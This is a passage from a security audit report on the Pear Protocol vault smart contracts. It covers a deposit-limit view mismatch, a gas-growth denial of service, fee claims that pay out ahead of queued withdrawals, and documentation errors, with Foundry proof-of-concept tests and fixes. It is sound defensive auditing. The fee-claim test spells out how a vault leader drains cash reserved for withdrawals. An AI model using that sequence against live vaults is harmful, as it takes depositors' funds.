It is Low because no shares remain, and a donation that lifts the vault's cash above what it still owes (leader fees, a reserved activation fee and management fees, `src/PearVault.sol:663-679`, `:1306-1310`) makes `totalAssets()` non-zero, after which the zero-supply branch prices `deposit()` 1:1 (`src/PearVault.sol:773-775`); `mint()` keeps the inherited conversion.

## Recommendation

Let a pre-upgrade vault restart when its supply is 0, it owes no leader or management fees and no activation fee is reserved, so a new depositor is not charged for them; the 1:1 branch then prices the deposit. Apply the same condition in `_guardDeposit()`:

```solidity
  bool owesFees = activationFeeReserved || leaderFeesOwed + _managementFee.leaderOwed + _managementFee.platformOwed != 0;
  if (nav == 0 && (totalSupply() != 0 || owesFees)) revert InvalidAmount();
```

`maxDeposit()` needs the same exception, which the vault cannot add alone: `Comptroller.depositAllowance()` returns 0 at `nav == 0` and takes no supply or fee argument (`src/Comptroller.sol:202-205`). For example, let `_remainingDepositAllowance()` pass a flag that skips that check when the vault may restart.

Alternatively, while each pre-upgrade vault still has holders, seed it with non-redeemable shares to `0xdead`, so its supply cannot reach zero. Either way, correct the comment at `src/PearVault.sol:823`.

## Team Response

Acknowledged.

# [L-03] `maxDeposit` and `maxMint` Ignore the New Third-Party Deposit Refusal and Quote Room for Deposits That Revert

## Severity

Low Risk

## Description

PR 37 made `_guardDeposit()` revert `NotAuthorized` when the caller names another receiver that already holds shares, unlocked or locked (`src/PearVault.sol:813`). `maxDeposit()` and `maxMint()` go through `_remainingDepositAllowance(receiver)`, which never looks at the caller, so `maxDeposit()` keeps quoting the smaller of the receiver's tier room and the vault's remaining capacity, in assets, and `maxMint()` its share equivalent, or `type(uint256).max` for the tier-exempt leader of an uncapped vault (`src/PearVault.sol:793-796`, `:1150-1155`, `src/Comptroller.sol:206-212`).

EIP-4626 says `maxDeposit()` "MUST return the maximum amount of assets deposit would allow to be deposited for receiver and not cause a revert". The function's NatSpec says its result is zero whenever `_guardDeposit()` would refuse (`src/PearVault.sol:1143-1147`), and `contract-reference.md:56` says the same for the max views. Holder-to-holder share transfers revert (`src/PearVault.sol:1908-1910`), so a router can neither deposit for a user who already holds shares nor deposit to itself and forward.

## Location of Affected Code

File: [src/PearVault.sol#L813](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L813)

```solidity
if (receiver != msg.sender && balanceOf(receiver) + userLockedShares[receiver] != 0) revert NotAuthorized();
```

File: [src/PearVault.sol#L1150-L1155](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1150-L1155)

```solidity
function _remainingDepositAllowance(address receiver) internal view returns (uint256) {
    if (status != VaultStatus.Active || !firstDepositLoaded || _inboundInFlight()) return 0;
    return comptroller().depositAllowance(
        receiver, receiver == _tierExempt(), userDepositAmount[receiver], _maxTotalDeposit, totalAssets()
    );
}
```

## Impact

An integrator that calls `maxDeposit(user)` and then `deposit(x, user)` for a user who already holds shares, unlocked or locked, gets a `NotAuthorized` revert, and aggregators that size deposits from the max views fail. It is Low because the deposit only reverts and no funds move.

## Recommendation

Mirror the guard in `_remainingDepositAllowance()`. The guard must be evaluated for the address that will call `deposit()`: on-chain, that is `msg.sender` when the depositing contract queries the view itself, and an off-chain `eth_call` must set `from` to it. EIP-4626 does not require the max views to be independent of the caller:

```solidity
  if (receiver != msg.sender && balanceOf(receiver) + userLockedShares[receiver] != 0) return 0;
```

Update `contract-reference.md:56` to match.

## Team Response

Fixed.

# [L-04] NAV Reads Grow With Every New Perp Dex, so `deposit` Stops Fitting a 3M-Gas Small Block at 32 to 47 Dexes

## Severity

Low Risk

## Description

Every NAV read asks HyperCore to precompile `0x080F` for the agent's perp account on each of the `dexCount` dexes, then probes index `dexCount` for a dex listed since. With a correct count, that index does not exist. Hyperliquid's [precompile docs](https://hyperliquid.gitbook.io/hyperliquid-docs/for-developers/hyperevm/interacting-with-hypercore) say a precompile "called on invalid inputs ... will return an error and consume all gas passed into the precompile call frame", so the probe burns its full 30k cap on every NAV read. Each dex read costs 7,336 gas.

`deposit()` reads NAV up to 6 times and never caches it (fee accrual, the deposit checks, `maxDeposit()`, `previewDeposit()`, the queue reserve and the cash-floor rebalance). Every new dex therefore adds about 52.5k gas to a deposit. HIP-3 dexes are permissionless, and `setPerpDexCount()` accepts only the live count. Listed spot tokens add up to 16 more reads per NAV read.

HyperEVM [small blocks hold 3M gas and big blocks 30M](https://hyperliquid.gitbook.io/hyperliquid-docs/for-developers/hyperevm/dual-block-architecture). Users are on small blocks unless they opt in.

## Location of Affected Code

File: [src/libraries/HyperliquidHelper.sol#L187-L199](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/libraries/HyperliquidHelper.sol#L187-L199)

```solidity
for (uint256 i = 0; i < dexCount; i++) {
    // code
    (bool success, bytes memory result) = ACCOUNT_MARGIN_SUMMARY_PRECOMPILE_ADDRESS
        .staticcall{ gas: PERP_DEX_PROBE_GAS }(abi.encode(uint32(i), agent));
    // code
}
(bool probed, bytes memory above) = ACCOUNT_MARGIN_SUMMARY_PRECOMPILE_ADDRESS
    .staticcall{ gas: PERP_DEX_PROBE_GAS }(abi.encode(uint32(dexCount), agent));
```

File: [src/PearVault.sol#L859-L864](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L859-L864)

```solidity
_accrueManagementFee();
_guardDeposit(assets, receiver);
// code
uint256 shares = super.deposit(assets, receiver);
```

File: [src/PearVault.sol#L1368-L1374](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1368-L1374)

```solidity
if (totalPendingShares > 0) {
    pendingWithdrawalAssets = super.previewRedeem(totalPendingShares);
}
// code
uint256 targetCash = (totalAssets() * _minCashFlowBPS) / 10000;
```

File: [src/Comptroller.sol#L692-L695](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L692-L695)

```solidity
function setPerpDexCount(uint256 newCount) external override onlyOwner {
    require(newCount > 0, "Perp dex count must be positive");
    require(HyperliquidHelper.perpDexExists(newCount - 1), "Perp dex count above live dexes");
    require(!HyperliquidHelper.perpDexExists(newCount), "Perp dex count below live dexes");
```

## Impact

Once the live count reaches 32 to 47 dexes (11 today) and the owner raises the stored count to match, which it must do or equity on the newer dexes drops out of NAV (`README.md:231`), a `deposit()` of any size no longer fits a 3M small block. It breaks at 32 dexes with 8 listed tokens and no USDC lend position, and at 47 with no listed token and a lend position. Users on the default small blocks can then no longer deposit. A sender who opts into big blocks can still deposit up to 537 to 552 dexes, but big blocks come about once a minute. Exits read NAV fewer times and keep working longer.

## Proof of Concept

The test forks HyperEVM so the real USDC runs, replaces the HyperCore precompiles with stand-ins that charge their live gas costs, and measures a 1,000 USDC `deposit()` into a USDC vault with the 10% cash floor and a pending withdrawal.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import { Vm } from "forge-std/Vm.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { VaultFixture, PearVault } from "test/VaultFixture.sol";
import { SpotMocks } from "test/SpotMocks.sol";
import { IVaultStructs } from "src/interfaces/IVaultStructs.sol";

/// HyperCore read precompile that burns `cost` gas and returns `outLen` bytes led by `retWord`.
/// An invalid input burns all forwarded gas; for 0x080F that is an index at or above `dexCount`.
contract GasPrecompile {
    uint256 internal immutable COST;
    uint256 internal immutable OUT_LEN;
    uint256 internal immutable DEX_COUNT;
    bool internal immutable ALWAYS_INVALID;
    uint64 internal immutable RET_WORD;

    constructor(uint256 cost, uint256 outLen, uint256 dexCount, bool alwaysInvalid, uint64 ret) {
        COST = cost;
        OUT_LEN = outLen;
        DEX_COUNT = dexCount;
        ALWAYS_INVALID = alwaysInvalid;
        RET_WORD = ret;
    }

    fallback(bytes calldata data) external returns (bytes memory out) {
        if (ALWAYS_INVALID || (DEX_COUNT != 0 && abi.decode(data[:32], (uint256)) >= DEX_COUNT)) {
            assembly { invalid() }
        }
        uint256 start = gasleft();
        while (start - gasleft() < COST) {}
        out = new bytes(OUT_LEN);
        if (RET_WORD != 0 && OUT_LEN >= 32) {
            uint256 w = uint256(RET_WORD);
            assembly { mstore(add(out, 32), w) }
        }
    }
}

contract DepositOutgrowsSmallBlockTest is VaultFixture {
    IERC20 constant USDC = IERC20(0xb88339CB7199b77E23DB6E890353E22632Ba630f);
    address constant LEND_STATE = 0x0000000000000000000000000000000000000811;
    address constant SPOT_PX = 0x0000000000000000000000000000000000000808;
    uint256 constant SMALL_BLOCK = 3_000_000;
    uint256 configId;

    function setUp() public override {
        vm.createSelectFork("https://rpc.hyperliquid.xyz/evm", 53_034_148);
        super.setUp();
        vm.prank(owner);
        configId = comptroller.createVaultConfig(IVaultStructs.VaultConfig(
            address(USDC), 0x2000000000000000000000000000000000000000, 0, "USDC", address(0), true
        ));
    }

    function test_DepositOutgrowsSmallBlock() public {
        // 1. Worst case, 8 listed tokens and no USDC lend position: fits at 31 dexes, not at 32.
        assertLt(_depositGas(31, 8, false), SMALL_BLOCK);
        assertGt(_depositGas(32, 8, false), SMALL_BLOCK);
        // 2. Best case, no listed token and a USDC lend position: fits at 46 dexes, not at 47.
        assertLt(_depositGas(46, 0, true), SMALL_BLOCK);
        assertGt(_depositGas(47, 0, true), SMALL_BLOCK);
    }

    /// Gas of a 1,000 USDC deposit into a USDC vault with the 10% cash floor and a pending
    /// withdrawal, with every HyperCore read charged its live cost (2026-12-04).
    function _depositGas(uint256 dexCount, uint256 listed, bool lendOk) internal returns (uint256 txGas) {
        uint256 snap = vm.snapshotState();
        _setL1Block(L1_BLOCK);
        PearVault v = _newVault();
        vm.prank(owner);
        v.setMinCashFlowBPS(1000);
        deal(address(USDC), user1, 20_000e6);
        vm.startPrank(user1);
        USDC.approve(address(v), 20_000e6);
        uint256 shares = v.deposit(20_000e6, user1);
        vm.stopPrank();
        _passDepositHold(v);
        vm.prank(user1);
        v.requestWithdrawal(shares / 4, user1);
        deal(address(USDC), address(v), USDC.balanceOf(address(v)) + 20_000e6);
        for (uint32 i = 0; i < listed; i++) {
            SpotMocks.mockMarket(107 + i, 150 + i, 0, 2, 8);
            vm.prank(owner);
            comptroller.listSpotToken(150 + i, 107 + i);
        }
        deal(address(USDC), user2, 1_000e6);
        vm.prank(user2);
        USDC.approve(address(v), type(uint256).max);

        vm.clearMockedCalls();
        _install(ACCOUNT_MARGIN_SUMMARY_PRECOMPILE, 7336, 128, dexCount, false, 0);
        _install(SPOT_BALANCE_PRECOMPILE, 6280, 96, 0, false, listed > 0 ? 1e8 : 0);
        _install(L1_BLOCK_NUMBER_PRECOMPILE, 2056, 32, 0, false, L1_BLOCK);
        _install(LEND_STATE, 7336, 128, 0, !lendOk, 0);
        _install(SPOT_PX, 3112, 32, 0, false, 1_000_000);
        vm.prank(owner);
        comptroller.setPerpDexCount(dexCount);

        txGas = _measure(v, abi.encodeWithSignature("deposit(uint256,address)", 1_000e6, user2));
        vm.revertToState(snap);
    }

    function _newVault() internal returns (PearVault v) {
        address agent = makeAddr("usdcAgent1");
        SpotMocks.mockBalance(agent, 0, 0);
        vm.mockCall(ACCOUNT_MARGIN_SUMMARY_PRECOMPILE, abi.encode(uint32(0), agent), abi.encode(0, 0, 0, 0));
        deal(address(USDC), owner, FIRST_DEPOSIT);
        vm.startPrank(owner);
        v = PearVault(factory.createVault(owner, agent, "Usdc", "d", "u", configId));
        v.setMinCashFlowBPS(0);
        USDC.approve(address(v), FIRST_DEPOSIT);
        v.loadFirstDeposit{ value: comptroller.getCreationDepositFee() + comptroller.getAgentGasFee() }(FIRST_DEPOSIT);
        vm.stopPrank();
        _passDepositHold(v);
    }

    /// Etches the stand-in, then corrects its burn by its own call overhead.
    function _install(address target, uint256 cost, uint256 outLen, uint256 dexCount, bool bad, uint64 ret) internal {
        vm.etch(target, address(new GasPrecompile(0, outLen, dexCount, false, ret)).code);
        uint256 overhead;
        assembly {
            mstore(0, 0)
            mstore(0x20, 0)
            let g := gas()
            pop(staticcall(gas(), target, 0, 64, 0, 0))
            overhead := sub(sub(g, gas()), 100)
        }
        vm.etch(target, address(new GasPrecompile(cost - overhead, outLen, dexCount, bad, ret)).code);
    }

    /// Transaction gas: execution with every touched account cold, plus intrinsic and calldata gas.
    function _measure(PearVault v, bytes memory data) internal returns (uint256 txGas) {
        vm.warp(block.timestamp + 1);
        vm.roll(block.number + 1);
        uint256 dry = vm.snapshotState();
        vm.startStateDiffRecording();
        vm.prank(user2);
        (bool ok,) = address(v).call(data);
        Vm.AccountAccess[] memory touched = vm.stopAndReturnStateDiff();
        require(ok, "deposit reverted");
        vm.revertToState(dry);
        for (uint256 i; i < touched.length; i++) {
            _cool(touched[i].account);
            _cool(touched[i].accessor);
        }
        assembly { pop(balance(v)) }
        for (uint256 i; i < data.length; i++) txGas += data[i] == 0 ? 4 : 16;
        vm.prank(user2);
        uint256 start = gasleft();
        (ok,) = address(v).call(data);
        txGas += start - gasleft() + 21_000;
        require(ok, "deposit reverted");
    }

    function _cool(address a) internal {
        if (a != address(this) && a != user2 && a != address(vm) && uint160(a) >= 0x1000) vm.cool(a);
    }
}
```

Save as `test/audit/DepositOutgrowsSmallBlock.t.sol` and run `forge test --match-path test/audit/DepositOutgrowsSmallBlock.t.sol -vv`. It forks the public RPC `https://rpc.hyperliquid.xyz/evm`, so it needs network access but no key.

The deposit costs 2,962,992 gas at 31 dexes and 3,015,498 at 32 in the worst case, and 2,994,702 at 46 and 3,047,220 at 47 in the best case.

## Recommendation

- In `deposit()`, read NAV once and price every step on it. Add `_accrueAndValue()`, which reads `_managementFeeBase()` once, accrues the fee on it and returns the NAV after the fee, and make `_accrueManagementFee()` call it.
- Pass that NAV to `_guardDeposit()` and to `depositAllowance()`. Replace `super.deposit()`, whose `maxDeposit()` and `previewDeposit()` read NAV again, with the allowance check, `assets.mulDiv(totalSupply() + 1, nav + 1, Math.Rounding.Floor)` (or `assets` at zero supply) and `_deposit()`.
- Pass `nav + assets` to `_autoRebalanceToCore()` and price the queue reserve and `targetCash` on it in place of `previewRedeem()` and `totalAssets()`. A deposit then costs about 8.75k gas per dex instead of 52.5k, and fits a 3M small block up to 297 to 311 dexes. PearVault keeps 40 bytes of size margin.
- To bound the cost for good, replace `setPerpDexCount()` with an owner-set list of the dexes the agent may trade and drop the probe at index `dexCount`. This is a design change: equity on a dex outside the list leaves NAV, against the rule in `README.md:231`.

## Team Response

Acknowledged.

# [L-05] `claimManagementFee` Pays Out While the Vault Is Paused and While an Inbound HyperCore Transfer Is Settling, Ahead of Queued Withdrawals

## Severity

Low Risk

## Description

Queued settlement is blocked while the vault is not Active and while a reported HyperCore to HyperEVM transfer is settling. `executeWithdrawal()` and `batchExecuteWithdrawal()` carry `onlyActiveVault` and call `_requireNoInboundInFlight()`.

The NatSpec of `executeWithdrawal()` states the reason for the status check: "a pause for a suspect NAV must stop payouts at that NAV".

`claimManagementFee()` carries neither guard. It pays the leader and Pear's fee recipient from vault cash. It reserves cash for the queue as `super.previewRedeem(totalPendingShares)` at the current NAV.

Paused vault: `setVaultStatus()` books management fees up to the status change. After `pearAdmin` pauses a vault for a suspect NAV, the leader can still claim the fees booked at that NAV. No function cancels or writes down a booked owed balance; only a claim pays it down. `forceManagementFeeToZero()` accrues first, then clears the rate settings and leaves the owed balances untouched.

Inbound transfer window: `management-fee-plan.md` states "Queued withdrawals and direct exits use the cash first; a claim pays from what's left after the queue." `reportInFlightFromCore()` opens a window of `IN_FLIGHT_BUFFER_BLOCKS` (300) HyperCore blocks. Once HyperCore debits the agent's spot balance, the funds are in neither leg: `_getInFlightAssets()` does not count the Core to EVM amount. `totalAssets()` drops by the amount in transit, and the queue reserve `previewRedeem(totalPendingShares)` drops with it.

The leader (the vault owner, an untrusted role) can call `claimManagementFee()` inside that window while management fees are owed and withdrawals are queued. The claim then pays out cash that the queue reserve covers at the true NAV.

## Location of Affected Code

File: [src/PearVault.sol#L1243-L1249](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1243-L1249)

```solidity
function claimManagementFee() external onlyOwnerOrPearAdmin nonReentrant {
    _accrueManagementFee();
    ManagementFeeAccounting.claim(
        _managementFee, comptroller(), vaultToken(),
        totalPendingShares == 0 ? 0 : super.previewRedeem(totalPendingShares)
    );
}
```

File: [src/PearVault.sol#L1715-L1722](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1715-L1722)

```solidity
function executeWithdrawal(
    uint256 withdrawalId
) external override nonReentrant onlyActiveVault {
    _requireNoInboundInFlight();
    _accrueManagementFee();
    // _withdraw validates existence and not-already-executed.
    _withdraw(withdrawalId);
}
```

## Impact

A pause for a suspect NAV does not stop management-fee payouts booked at that NAV. For example, the leader collects 329.51 from a Paused vault while `executeWithdrawal()` reverts with `VaultNotActive`. During a reported inbound transfer, the leader takes vault cash ahead of queued withdrawals: the claim moves 3,305.09 out and leaves 16,328.79 of cash for a queue worth 19,632.88 at the true NAV.

## Proof of Concept

A vault with a NAV of 199,999 USDC keeps 20,000 of cash on HyperEVM and 180,000 on HyperCore. A 200 bps management fee is set and, after the 30-day notice, accrues for 335 days. `user1` queues a withdrawal. The leader claims once while the vault is Paused, and once while a 150,000 bridge-back is in transit. The fixture's 6-decimal token stands in for USDC.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import { VaultFixture, PearVault } from "test/VaultFixture.sol";
import { IPearVault } from "src/interfaces/IPearVault.sol";

contract ManagementFeeClaimTimingTest is VaultFixture {
    function test_ClaimPaysWhileQueuedSettlementIsBlocked() public {
        vm.prank(owner);
        comptroller.setManagementFeePlatformBps(1000);
        PearVault v = _newVault(0, 0);
        vm.prank(owner);
        comptroller.setManagementFeeRate(address(v), 200);
        uint256 user1Shares = _deposit(v, user1, 100_000e6);

        // 1. 180,000 USDC sits on HyperCore, 20,000 in the vault; 335 days of fees accrue
        //    (365 days less the 30-day notice).
        vm.prank(address(v));
        assertTrue(token.transfer(address(0xdead), 180_000e6));
        _mockAgent(v.agent(), 180_000e8);
        vm.warp(block.timestamp + 365 days);
        v.accrueManagementFee();
        assertEq(v.leaderManagementFeesOwed() + v.platformManagementFeesOwed(), 3_671_214_520);

        // 2. user1 queues a withdrawal worth 19,632.88 USDC at the true NAV.
        uint256 id = v.nextWithdrawalId();
        vm.prank(user1);
        v.requestWithdrawal(user1Shares / 5, user1);
        uint256 queueValue = v.convertToAssets(v.totalPendingShares());
        assertEq(queueValue, 19_632_876_712);

        // 3. pearAdmin pauses the vault: settlement reverts, but the leader's claim pays.
        vm.prank(pearAdmin);
        v.setVaultStatus(IPearVault.VaultStatus.Paused);
        vm.expectRevert(IPearVault.VaultNotActive.selector);
        v.executeWithdrawal(id);
        uint256 leaderBefore = token.balanceOf(owner);
        vm.prank(owner);
        v.claimManagementFee();
        assertEq(token.balanceOf(owner) - leaderBefore, 329_510_960);
        vm.prank(pearAdmin);
        v.setVaultStatus(IPearVault.VaultStatus.Active);

        // 4. pearAdmin reports a 150,000 USDC bridge-back and HyperCore debits the agent.
        vm.prank(pearAdmin);
        v.reportInFlightFromCore(150_000e6);
        _mockAgent(v.agent(), 30_000e8);
        vm.expectRevert(IPearVault.InFlightTransferPending.selector);
        v.executeWithdrawal(id);

        // 5. Inside the window the claim pays out 3,305.09 USDC of the queue's cash.
        uint256 cashBefore = token.balanceOf(address(v));
        vm.prank(owner);
        v.claimManagementFee();
        assertEq(cashBefore - token.balanceOf(address(v)), 3_305_091_232);

        // 6. The vault keeps 16,328.79 USDC for a 19,632.88 USDC queue.
        assertEq(token.balanceOf(address(v)), 16_328_785_480);
        assertLt(token.balanceOf(address(v)), queueValue);
    }
}
```

Save as `test/audit/ManagementFeeClaimTiming.t.sol` (the test contract inherits `VaultFixture`) and run `forge test --match-path test/audit/ManagementFeeClaimTiming.t.sol -vv`.

## Recommendation

- Guard `claimManagementFee()` like `executeWithdrawal()`. Owed balances stay booked, so the claim waits until the vault is Active and no inbound transfer is settling.

```diff
-    function claimManagementFee() external onlyOwnerOrPearAdmin nonReentrant {
+    function claimManagementFee() external onlyOwnerOrPearAdmin nonReentrant onlyActiveVault {
+        _requireNoInboundInFlight();
         _accrueManagementFee();
```

## Team Response

Fixed.

# [I-01] The Investor Guides Omit the Management Fee and Misstate When Withdrawals Can Be Filed and Settled

## Severity

Informational Risk

## Description

`README.md` and `withdrawals-and-fees.md` are the investor guides to exits and fees, and three of their statements do not match the code at `8c95a82`.

1. **Neither guide explains that the management fee lowers the share price exits are paid at.** `README.md:81` opens the fee section with "Two fees apply on the way out:", and `withdrawals-and-fees.md` promises "exactly what fees apply" (`:3`), lists only the two exit fees (`:49`) and names the management fee only in passing (`:66`). A vault may charge up to 2% a year (`MAX_MANAGEMENT_FEE_BPS = 200`, `src/Comptroller.sol:98`), and `totalAssets()`, which prices every exit, deducts it (`src/PearVault.sol:653-654`). PR 37 added the fee; the lines at `README.md:81` and `withdrawals-and-fees.md:3`, `:49` predate it.
2. **Settlement is not open "at any time".** `README.md:109` says `executeWithdrawal()` / `batchExecuteWithdrawal()` "are open to **anyone at any time**", the roles table gives "Anyone" "withdrawal execution, at any time" (`README.md:158`), and `withdrawals-and-fees.md` says "anyone, at any time" in the diagram (`:15`) and at the start of step 3 (`:35`). Both functions require the vault Active (`onlyActiveVault`) and no reported inbound transfer still within its crediting window (`src/PearVault.sol:314-317`), and a caller other than pearAdmin can settle requests only from the head of the queue, in order (`src/PearVault.sol:1451-1456`, `:1715-1718`, `:1738-1744`). The in-flight block predates PR 37, so the text was already inexact at `1cc0c81`; PR 37 added the queue-order and Active rules, which leave a caller other than pearAdmin only the first pending request, and wrote them into the rest of step 3 at `:35` without updating the other lines.
3. **Filing is blocked during the deposit hold.** `withdrawals-and-fees.md:30` says that during the `DEPOSIT_HOLD_BLOCKS` window "requests stay open", and step 1 of the queued path (`:33`) does not mention the hold. `requestWithdrawal()` reverts `DirectWithdrawNotAllowed` within `DEPOSIT_HOLD_BLOCKS` of a deposit credited to the caller (`src/PearVault.sol:910`), as `known-issues.md:680-681` also states. PR 37 added the hold and the sentence at `:30`.

## Location of Affected Code

File: [README.md#L81](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/README.md#L81)

```markdown
Two fees apply on the way out:
```

File: [src/PearVault.sol#L653-L654](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L653-L654)

```solidity
uint256 nav = _managementFeeBase();
return nav - _pendingManagementFee(nav);
```

File: [README.md#L109](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/README.md#L109)

```markdown
- `forceCancelWithdrawal` — clear a request that can never be paid (e.g. a blacklisted receiver). `executeWithdrawal` / `batchExecuteWithdrawal` are open to **anyone at any time** — the requester claims their own exit as soon as the vault holds the cash.
```

File: [README.md#L158](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/README.md#L158)

```markdown
| **Anyone** | — | withdrawal execution, at any time — it pays only from cash the vault holds (its free balance, then the agent's HyperEVM balance) |
```

File: [src/PearVault.sol#L1451-L1456](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1451-L1456)

```solidity
if (!_isPearAdmin()) {
    uint256 head = _withdrawalHead;
    while (head < withdrawalId && (head == 0 || withdrawalQueue[head].executed)) ++head;
    if (head != withdrawalId) revert WithdrawalOutOfOrder();
    _withdrawalHead = withdrawalId + 1;
}
```

File: [withdrawals-and-fees.md#L30](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/withdrawals-and-fees.md#L30)

```markdown
i.e. the vault's liquid EVM balance covers this redemption's gross cost **plus everything already queued**. For `withdraw(assets)`, the public `canDirectWithdraw(assets)` grosses up the requested net amount before checking. If the check passes, the burn + payout happen in the same transaction. If not, it reverts `DirectWithdrawNotAllowed` and the user must queue. The same error comes back for `DEPOSIT_HOLD_BLOCKS` (300) blocks after any deposit credited to the share owner, bootstrap included, and `maxRedeem` / `maxWithdraw` read 0 meanwhile; requests stay open (known-issues L-14).
```

File: [withdrawals-and-fees.md#L33](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/withdrawals-and-fees.md#L33)

```markdown
1. **`requestWithdrawal(shares, receiver)`** (any holder) — checks the user's _unlocked_ shares with `balanceOf(user)` because locked shares have already been transferred into the vault. Dust requests whose gross value is zero or below `minFeeAmount` revert up front. The call then **locks** the shares by transferring them into the vault contract and records a `WithdrawalRequest{user, receiver, shares, timestamp, executed, feeTerms}` under a new `withdrawalId`. `feeTerms` locks the withdrawal fee the request pays at settlement (see [Fee terms](#fee-terms-are-fixed-when-the-exit-is-filed)). Increments `totalPendingShares` + `userLockedShares[user]`.
```

File: [src/PearVault.sol#L910](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L910)

```solidity
if (block.number < lastDepositBlock[msg.sender] + DEPOSIT_HOLD_BLOCKS) revert DirectWithdrawNotAllowed();
```

## Impact

A holder is not told that a fee of up to 2% a year lowers the share price their exit is paid at, and is told they can file during the deposit hold and settle any request at any time; no execution path is affected.

## Recommendation

1. `README.md:81`: "Two fees apply on the way out. A third, the management fee (up to 2% a year, set by the leader), is not taken at exit: `totalAssets()` deducts it as it builds up, so every exit is already priced net of it." In `withdrawals-and-fees.md`, before "## Fees on the way out" (`:47`), add: "## Management fee — A vault may charge up to 2% a year (`MAX_MANAGEMENT_FEE_BPS = 200`). `totalAssets()` deducts booked and pending fees, so share prices, previews and exits are already net of it. It is not taken from an exit; the owner or pearAdmin calls `claimManagementFee()` to pay the leader and Pear's fee recipient."
2. `README.md:109`: replace "are open to **anyone at any time** — the requester claims their own exit as soon as the vault holds the cash." with "are open to **anyone**, in queue order, while the vault is Active and no inbound transfer is pending; pearAdmin may skip ahead." `README.md:158`: replace "withdrawal execution, at any time" with "settling the first pending withdrawal while the vault is Active and no inbound transfer is pending". `withdrawals-and-fees.md:15`: replace "anyone, at any time" with "anyone, in queue order, while the vault is Active and no inbound transfer is pending; pearAdmin may skip ahead"; at `:35`, replace the whole parenthetical with the same text.
3. `withdrawals-and-fees.md:30`: replace "; requests stay open (known-issues L-14)." with ". `requestWithdrawal()` reverts with the same error in the same window; a request filed before the deposit stays settleable (known-issues L-14)." `:33`: after "(any holder) —" insert "reverts `DirectWithdrawNotAllowed` within `DEPOSIT_HOLD_BLOCKS` (300) blocks of a deposit credited to the caller;".

## Team Response

Fixed.

# [I-02] The Upgrade Runbook, Cast-Runner and Fee Plan Give Steps That Cost a Holder Their Queue Place, Revert, or Leave a Fee Claim Unpaid

## Severity

Informational Risk

## Description

`upgrade-runbook.md`, `cast-runner.md` and `management-fee-plan.md` give operators four procedures that do not match the code at `8c95a82`.

1. **Step 4 force-cancels a head that is only short of cash.** `upgrade-runbook.md:36` says that when the head "cannot be paid (a blocked receiver, dust, or more than the cash on hand), pearAdmin force-cancels it". A cash-short head settles once funds come home (`src/PearVault.sol:1477-1482`), but `_cancelWithdrawal()` ends the request and returns the shares (`:1819-1830`), so the holder must re-file at the tail under the fee terms then in force (`:923`, `:928`) and loses their queue place and, for a request filed after the upgrade, the terms locked at filing. PR 37 added step 4.
2. **The batch settlement command always reverts.** `cast-runner.md:379-381` sends `batchExecuteWithdrawal()` with `"[0,1,2]"`. PR 37 added a strictly ascending check that starts from `previousId = 0` (`src/PearVault.sol:1750-1753`), so id 0 reverts `InvalidWithdrawal`; at `1cc0c81` the batch skipped id 0, which never holds a request (`src/PearVault.sol:520`). The command was not updated.
3. **The fee plan omits the transfer a fee claim needs when bridged funds land with the agent.** `management-fee-plan.md:204` says that what a claim cannot pay "stays owed, and Pear brings money home from HyperCore the same way it does for queued withdrawals." A single queued settlement pulls its shortfall from the agent's HyperEVM wallet (`src/PearVault.sol:1478-1482`), but a claim pays only from the vault's own balance above its reserves (`src/Comptroller.sol:239-241`, `src/libraries/ManagementFeeAccounting.sol:44`), so money brought home to the agent pays the claim only once the agent transfers it to the vault. PR 37 added the plan and `claimManagementFee()`.
4. **The runbook's library step makes the upgrade broadcast revert.** `upgrade-runbook.md:77` says "Forge deploys the library in the same run". PR 37 made `PearVault` link the external `ManagementFeeAccounting` library (`src/libraries/ManagementFeeAccounting.sol:24`, `:40`), so `script/Upgrade.s.sol` and `script/Deploy.s.sol` link it too, and forge simulates the library deployment from the sender before the script runs and queues it for broadcast. That simulated deployment advances the sender's nonce, so under `--broadcast` the sender guard finds the pending nonce below the simulated one and reverts with "sender has pending transactions" (`script/SenderScript.sol:12`, `:17-23`) before anything is sent; steps 8 to 10 cannot be broadcast as written. A dry run does not run this guard. PR 37 added the library and the line.

## Location of Affected Code

File: [upgrade-runbook.md#L36](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/upgrade-runbook.md#L36)

```markdown
